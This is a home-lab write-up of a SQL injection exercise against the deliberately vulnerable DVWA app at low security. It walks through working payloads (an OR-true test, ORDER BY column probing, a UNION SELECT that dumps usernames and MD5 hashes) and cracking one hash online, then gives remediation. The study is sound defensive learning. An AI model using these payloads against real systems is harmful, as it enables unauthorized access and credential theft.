# SQL Injection — DVWA (Low)

| | |
|---|---|
| **Target** | DVWA, SQL Injection module |
| **Security level** | Low |
| **Environment** | Raspberry Pi 4 (`kalipi`, `192.168.0.204`), Apache/MariaDB/PHP |
| **Attacker host** | Arch Linux laptop |
| **Vulnerability class** | CWE-89 — SQL Injection |
| **Impact** | Full user table disclosure, credential (hash) extraction, one password cracked |

---

## Overview

DVWA's SQL Injection page takes a `User ID` parameter and passes it into a query without sanitization or parameterization. This writeup documents the full chain from confirming the injection point through to extracting and cracking a real password hash.

---

## Steps

### 1. Confirm the injection point

Payload:
```sql
1' OR '1'='1
```

Submitted in the `id` parameter. The application returned every row in the `users` table instead of a single record, confirming the input is concatenated directly into the SQL query with no sanitization.

**Result:**

| First name | Surname |
|---|---|
| admin | admin |
| Gordon | Brown |
| Hack | Me |
| Pablo | Picasso |
| Bob | Smith |

---

### 2. Determine column count

UNION-based extraction requires matching the original query's column count. Tested incrementally:

```sql
1' ORDER BY 1-- -
1' ORDER BY 2-- -
1' ORDER BY 3-- -
```

**Result:** query errors at `ORDER BY 3`, confirming the underlying query returns exactly 2 columns.

---

### 3. Confirm UNION injection

```sql
1' UNION SELECT NULL, NULL-- -
```

**Result:** returned an additional row with empty fields alongside the legitimate `admin` result, no SQL errors. Confirms the 2-column UNION injection is viable.

---

### 4. Extract credentials

```sql
1' UNION SELECT user, password FROM users-- -
```

**Result:** dumped every username and password hash from the `users` table directly into the page output.

| Username | Password hash (MD5) |
|---|---|
| admin | `5f4dcc3b5aa765d61d8327deb882cf99` |
| gordonb | `e99a18c428cb38d5f260853678922e03` |
| 1337 | `8d3533d75ae2c3966d7e0d4fcc69216b` |
| pablo | `0d107d09f5bbe40cade3de5c9e1e9b7` |
| smithy | `5f4dcc3b5aa765d61d8327deb882cf99` |

**Observation:** `admin` and `smithy` share an identical hash. MD5 is deterministic and unsalted in this configuration, so identical passwords always produce identical hashes. This mirrors a common real-world pattern, password reuse, and it's exactly what makes precomputed hash lookups effective at scale.

---

### 5. Crack a hash

Submitted the shared hash to [CrackStation](https://crackstation.net), which checks against precomputed lookup tables built from common wordlists.

```
5f4dcc3b5aa765d61d8327deb882cf99  →  password
```

**Result:** cracked instantly.

**Why it cracked instantly:** this isn't a reflection of technique, it's an unsalted MD5 hash of an extremely common password already present in precomputed tables. A salted hash, or a genuinely strong/unique password, would not have resolved this way regardless of lookup table size. The weak point here is the password choice and the absence of salting, not the cracking method.

---

## Summary table

| Step | Payload / Action | Result |
|---|---|---|
| Confirm vulnerability | `1' OR '1'='1` | Full user table dumped |
| Determine columns | `1' ORDER BY 3-- -` | Query breaks, confirms 2 columns |
| Confirm UNION works | `1' UNION SELECT NULL, NULL-- -` | Clean injection, no errors |
| Extract credentials | `1' UNION SELECT user, password FROM users-- -` | Usernames + MD5 hashes dumped |
| Crack hash | CrackStation (precomputed lookup) | `5f4dcc3b...` → `password` |

---

## Root cause

Unsanitized user input concatenated directly into a SQL query (classic UNION-based injection), combined with unsalted MD5 hashing on the storage side that offers no protection against common/weak passwords.

## Remediation

- **Use parameterized queries / prepared statements** instead of string concatenation. This alone would have prevented the entire injection chain regardless of password strength.
- **Salt all password hashes** before storage, so identical passwords do not produce identical hashes and precomputed lookup tables become ineffective.
- **Use a modern password hashing algorithm** (bcrypt, scrypt, or Argon2) rather than MD5, all of which are designed to be computationally expensive to brute-force at scale.
- **Enforce minimum password complexity/strength** at the application level, since even a properly salted strong-algorithm hash offers limited protection if the underlying password is trivially guessable.

---

## Evidence

Screenshots referenced in this writeup:
- `step_1.png` — boolean-based injection confirming the vulnerability
- `union_injection.png` — UNION column-count confirmation
- `data_extraction_result.png` — full credential extraction
- `crackstation.png` — hash cracked to plaintext

---

*Part of the [home-lab](https://github.com/infinitedomain314/home-lab) series — DVWA vulnerability writeups.*
